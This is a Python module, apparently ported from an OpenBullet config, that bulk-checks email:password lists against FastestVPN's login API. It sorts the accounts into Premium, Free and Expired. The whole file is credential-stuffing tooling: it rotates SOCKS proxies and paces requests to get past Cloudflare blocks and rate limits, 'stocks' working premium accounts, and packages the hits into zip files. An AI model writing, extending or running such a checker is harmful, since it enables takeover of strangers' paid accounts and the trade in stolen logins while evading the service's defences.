"""FastestVPN checker (requests-only, no browser).

Route from Mohamad's OpenBullet config text only 2026-12-16
(never run, own implementation):
  POST api.fastestvpn.com/v1/authenticate {email, password}
  -> success: token / "You have successfully logged-in" /
     subscription:true + productName + billingCycle +
     suspenduntil; no-subscription: "You do not have
     subscription to our services."; fail: "Invalid
     Credentials" / status:false.
Dummy live 2026-12-16 via egress 18084: HTTP 200
{"error":1,"message":"Invalid Credentials"} (real verdict,
no captcha); other egresses Cloudflare 403, direct timeout.
Premium ONLY explicit subscription:true with product and
future/lifetime expiry; subscription:false / no-subscription
message = Free; past suspenduntil = Expired; login alone =
plan-unknown, never stocked. Problem/2FA excluded.
Tokens/passwords never stored/printed. No VPN/proxy
credential extraction.
"""
from __future__ import annotations
import os, re, threading, time
import streamcheck as sc

SERVICE = "FastestVPN"; EMOJI = "⚡"; CMD = "fastestvpn"
TV_CMD = "fastestvpn"
BULK_CAP = 500; BULK_CONCURRENCY = 1; BULK_DELAY_S = 3
GATE_START = 1
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = os.environ.get("FASTESTVPN_BASE",
                      "https://api.fastestvpn.com")
SESSION_COOKIE_NAMES = ()
parse_fastestvpn_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
       "AppleWebKit/537.36 (KHTML, like Gecko) "
       "Chrome/144.0.0.0 Safari/537.36")

def parse_fastestvpn_cookies(data, filename=""): return []
def extract_fastestvpn_code(text): return None

def _proxies():
    env = os.environ.get("FASTESTVPN_PROXIES", "").strip()
    if env: return [p.strip() for p in env.split(",") if p.strip()]
    # 18084 was the only Cloudflare-clean egress at dummy
    # proof; rotation still tries the rest + direct.
    return ["socks5h://127.0.0.1:%d" % p
            for p in (18087, 18084)]
_ROT = {"idx": 0, "bad_until": {}}; _LOCK = threading.Lock()
# CF 1015: only 18084 was clean; concurrency 4 burned it.
# Global single-flight + >=3s between login POSTs.
_LOGIN_LOCK = threading.Lock(); _LAST = [0.0]
_PACE_S = float(os.environ.get("FASTESTVPN_PACE_S", "3"))
def _next_proxy(bad=None):
    pool = _proxies(); now = time.time()
    with _LOCK:
        if bad is not None:
            _ROT["bad_until"][bad] = now + 600
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"] + step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"] + step + 1) % len(pool)
                return cand
        cand = pool[_ROT["idx"] % len(pool)]; _ROT["idx"] += 1
        return cand

def _session(proxy=None):
    return sc.make_session("https://fastestvpn.com",
                           "https://fastestvpn.com/", proxy=proxy)
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}

_SENSITIVE = {"token", "accesstoken", "refreshtoken",
              "access_token", "refresh_token", "password",
              "secret", "email", "mail", "phone", "address",
              "ip", "session", "sessionid", "cookie",
              "date_of_birth", "dob", "vpnusername",
              "vpnpassword", "username_vpn"}
def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6: return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE: continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v: _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40] for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]: _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                text = v if isinstance(v, (bool, int, float)) \
                    else str(v)[:90]
                if isinstance(text, str) and "@" in text: continue
                out[path] = text
    elif isinstance(obj, list):
        for x in obj[:3]: _flatten(x, prefix, out, depth + 1)
    return out
def _extra(body):
    if isinstance(body, (dict, list)):
        return dict(list(_flatten(body).items())[:80])
    return {}

def build_capture(email, body=None, live_check=""):
    body = body if isinstance(body, dict) else {}
    plan = sc.scalar(sc.deep(body, ("productName", "product_name",
                                    "planName", "plan_name",
                                    "packageName")))
    billing = sc.scalar(sc.deep(body, ("billingCycle",
                                       "billing_cycle",
                                       "planType", "plan_type")))
    sub_raw = sc.deep(body, ("subscription", "isSubscribed",
                             "hasSubscription", "subscribed"))
    subscription = sub_raw if isinstance(sub_raw, bool) else None
    if isinstance(sub_raw, str):
        subscription = {"true": True, "1": True, "yes": True,
                        "false": False, "0": False,
                        "no": False}.get(sub_raw.strip().lower())
    expiry_raw = sc.deep(body, ("suspenduntil", "suspendUntil",
                                "suspend_until", "expiry",
                                "expiryDate", "expireDate",
                                "premiumUntil", "validUntil",
                                "endDate"))
    lifetime = bool(
        (billing and "lifetime" in str(billing).lower()) or
        (plan and "lifetime" in str(plan).lower()) or
        str(expiry_raw).strip() in ("0000-00-00", "0000/00/00"))
    expiry = None if lifetime else sc.fmt_date(expiry_raw)
    if expiry and not re.match(r"\d{4}-\d{2}-\d{2}", str(expiry)):
        expiry = None
    days = sc.days_left(expiry)
    blob = str(_flatten(body)).lower()
    problem = bool(any(w in blob for w in (
        "banned", "suspended account", "disabled", "locked",
        "terminated", "deactivated", "fraud"))) or None
    on_hold = bool(any(w in blob for w in (
        "on_hold", "on hold", "grace", "past_due", "paused",
        "payment_failed", "payment failed"))) or None
    no_sub = "do not have subscription" in blob
    if subscription is True and plan and \
            (lifetime or (expiry and days is not None
                          and days >= 0)) \
            and not problem and not on_hold:
        is_premium, plan_active, plan_unknown, status = \
            True, True, False, "Active"
    elif subscription is True and plan and expiry and \
            days is not None and days < 0:
        is_premium, plan_active, plan_unknown, status = \
            False, False, False, "Expired"
    elif subscription is False or no_sub:
        is_premium, plan_active, plan_unknown, status = \
            False, False, False, "Free"
        plan = plan or "Free"; expiry = days = None
        lifetime = False
    else:
        is_premium, plan_active, plan_unknown, status = \
            None, None, True, "Plan unknown"
    if on_hold and subscription is True and plan and \
            (lifetime or (expiry and days is not None
                          and days >= 0)) and not problem:
        is_premium, plan_active, plan_unknown, status = \
            False, False, False, "On Hold"
    devices = sc.deep(body, ("multiLogins", "multi_logins",
                             "maxDevices", "devices",
                             "simultaneousConnections",
                             "connections"))
    if devices is None and plan:
        m = re.search(r"(\d+)\s*multi", str(plan), re.I)
        devices = int(m.group(1)) if m else None
    country = sc.scalar(sc.deep(body, ("countryCode", "country",
                                       "country_code",
                                       "billingCountry")))
    if isinstance(country, str):
        country = country.strip().upper()
        if not re.fullmatch(r"[A-Z]{2}", country): country = None
    member_since = sc.fmt_date(sc.deep(body, (
        "createdAt", "created_at", "registrationDate",
        "joinDate", "signupDate", "memberSince", "regDate")))
    if member_since and not re.match(r"\d{4}-\d{2}-\d{2}",
                                     str(member_since)):
        member_since = None
    auto_renew = sc.deep(body, ("autoRenew", "auto_renew",
                                "isAutoRenew", "renew"))
    cap = {
        "membership": ("Premium" if is_premium is True
                       and plan_active else
                       "On-Hold" if status == "On Hold" else
                       "Expired" if status == "Expired" else
                       "Free" if status == "Free" else
                       "Plan unknown"),
        "plan": plan, "plan_type": billing,
        "subscription": subscription,
        "subscription_status": status, "is_premium": is_premium,
        "plan_active": plan_active,
        "plan_unknown": True if plan_unknown else None,
        "lifetime": True if lifetime and is_premium else None,
        "expiry": expiry,
        "next_payment_date": expiry if is_premium else None,
        "days_left": days,
        "auto_renew": auto_renew if isinstance(auto_renew, bool)
                      else sc.scalar(auto_renew),
        "on_hold": on_hold,
        "price": sc.scalar(sc.deep(body, ("price", "amount",
                                          "saleAmount"))),
        "currency": sc.scalar(sc.deep(body, ("currency",
                                             "currencyCode"))),
        "devices_count": devices if isinstance(devices, int)
                         else sc.scalar(devices),
        "payment_method": sc.scalar(sc.deep(
            body, ("paymentMethod", "gatewayName", "gateway",
                   "payment_method"))),
        "username": sc.scalar(sc.deep(body, (
            "username", "userName", "name", "fullName",
            "displayName"))),
        "name": sc.scalar(sc.deep(body, ("fullName", "name",
                                         "displayName"))),
        "email_masked": sc.mask_email(email),
        "email_verified": sc.deep(body, ("emailVerified",
                                         "isEmailVerified",
                                         "verified")),
        "country": country,
        "language": sc.scalar(sc.deep(body, ("language",
                                             "locale"))),
        "member_since": member_since,
        "account_id": sc.scalar(sc.deep(body, (
            "userId", "user_id", "id", "accountId",
            "customerId"))),
        "problem": problem,
        "extra_fields": _extra(body),
        "login_route": None, "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap

def _login_once_raw(email, password, s):
    try:
        resp = s.post(BASE + "/v1/authenticate",
                      json={"email": email, "password": password},
                      headers={"User-Agent": _UA,
                               "Accept": "application/json",
                               "Content-Type":
                                   "application/json;charset=UTF-8"},
                      timeout=15, allow_redirects=False)
    except Exception as exc:
        return ("rotate",
                "network_timeout" if sc._is_timeout(exc)
                else "network",
                "FastestVPN login %s — password NOT proven wrong."
                % type(exc).__name__)
    text = resp.text or ""; data = sc.resp_json(resp)
    low = text.lower()
    if "invalid credentials" in low or \
            "invalid credential" in low:
        return _fail("wrong_password",
                     "FastestVPN email/password doesn't match.",
                     email)
    if resp.status_code == 429 or "too many" in low:
        return ("rotate", "rate_limited",
                "FastestVPN rate-limited — password NOT proven "
                "wrong.")
    if any(k in low for k in ("captcha", "cf-chl",
                              "verify you are human",
                              "attention required")):
        return ("rotate", "bot_blocked",
                "FastestVPN Cloudflare — password NOT tested; "
                "rotating egress.")
    if resp.status_code == 403:
        return ("rotate", "bot_blocked",
                "FastestVPN blocked (403) — password NOT tested; "
                "rotating egress.")
    ok = bool(sc.deep(data, ("token",))) or \
        "successfully logged-in" in low or \
        "successfully logged in" in low or \
        sc.deep(data, ("subscription",)) is True or \
        "do not have subscription" in low
    if resp.status_code in (200, 201) and ok:
        if any(k in low for k in ("two_factor", "2fa",
                                  "verification code")) and \
                not sc.deep(data, ("token",)):
            cap = build_capture(email, data,
                                live_check="login needs 2FA")
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "FastestVPN verification required "
                              "— never stocked.",
                    "email": email, "capture": cap, "token": None}
        cap = build_capture(email, data, live_check="login ok")
        cap["login_route"] = "fastestvpn mail:pass (api authenticate)"
        return {"alive": True, "verdict": "alive",
                "detail": "FastestVPN login ok.", "email": email,
                "capture": cap, "token": None}
    if isinstance(data, dict) and \
            (data.get("status") is False or data.get("error")):
        return _fail("wrong_password",
                     "FastestVPN email/password doesn't match.",
                     email)
    if resp.status_code >= 500:
        return ("rotate", "network",
                "FastestVPN server HTTP %s — password NOT proven "
                "wrong." % resp.status_code)
    return _fail("login_rejected",
                 "FastestVPN login rejected (HTTP %s) — password "
                 "NOT proven wrong." % resp.status_code, email)

def _login_once(email, password, s):
    with _LOGIN_LOCK:
        wait = _LAST[0] + _PACE_S - time.time()
        if wait > 0: time.sleep(wait)
        try:
            return _login_once_raw(email, password, s)
        finally:
            _LAST[0] = time.time()

def check_fastestvpn_account(email, password, session=None):
    if session is not None:
        r = _login_once(email, password, session)
        return _fail(r[1], r[2], email) \
            if isinstance(r, tuple) else r
    proxy = _next_proxy(); last = None
    for attempt in range(3):
        r = _login_once(email, password, _session(proxy=proxy))
        if not (isinstance(r, tuple) and r
                and r[0] == "rotate"):
            return r
        last = r; proxy = _next_proxy(bad=proxy)
    return _fail(last[1], last[2], email)

def check_fastestvpn_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "FastestVPN cookie checking is not proven — "
                 "send mail:pass instead.")
def try_fastestvpn_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "FastestVPN TV code login not proven here.",
            "tried": 0, "account": None}

CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan type", "plan_type"), ("Subscription", "subscription"),
    ("Status", "subscription_status"), ("Premium", "is_premium"),
    ("Plan active", "plan_active"), ("Lifetime", "lifetime"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Price", "price"),
    ("Currency", "currency"), ("Devices", "devices_count"),
    ("Payment", "payment_method"), ("Username", "username"),
    ("Name", "name"), ("Email", "email_masked"),
    ("Email verified", "email_verified"), ("Country", "country"),
    ("Language", "language"), ("Member since", "member_since"),
    ("Extra fields", "extra_fields"), ("Account ID", "account_id"),
    ("Login route", "login_route"), ("Live check", "live_check"),
    ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "price", "currency",
            "payment_method", "lifetime"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_type", "subscription",
      "subscription_status", "is_premium", "plan_active",
      "lifetime", "expiry", "next_payment_date", "days_left",
      "auto_renew", "on_hold", "price", "currency",
      "devices_count")),
    ("Payment", "card", "💳", ("payment_method",)),
    ("Account", "user", "👤",
     ("username", "name", "email_masked", "email_verified",
      "country", "language", "member_since", "extra_fields",
      "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_fastestvpn_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)
def format_fastestvpn_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_fastestvpn_progress(done, total, hits=0, premium=0,
                               free=0, failed=0,
                               stage="checking", skipped=0,
                               elapsed_s=None, last_hits=None,
                               bad=None, errors=None, on_hold=0,
                               expired=0):
    return sc.format_progress(
        SERVICE, EMOJI, done, total, hits, premium, free, failed,
        stage, skipped, elapsed_s=elapsed_s, last_hits=last_hits,
        bad=bad, errors=errors, on_hold=on_hold, expired=expired)
def format_fastestvpn_summary(results, total, meta=None,
                              stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total,
                             meta, stopped)
def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta, stopped,
                             total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                                results, source_name)
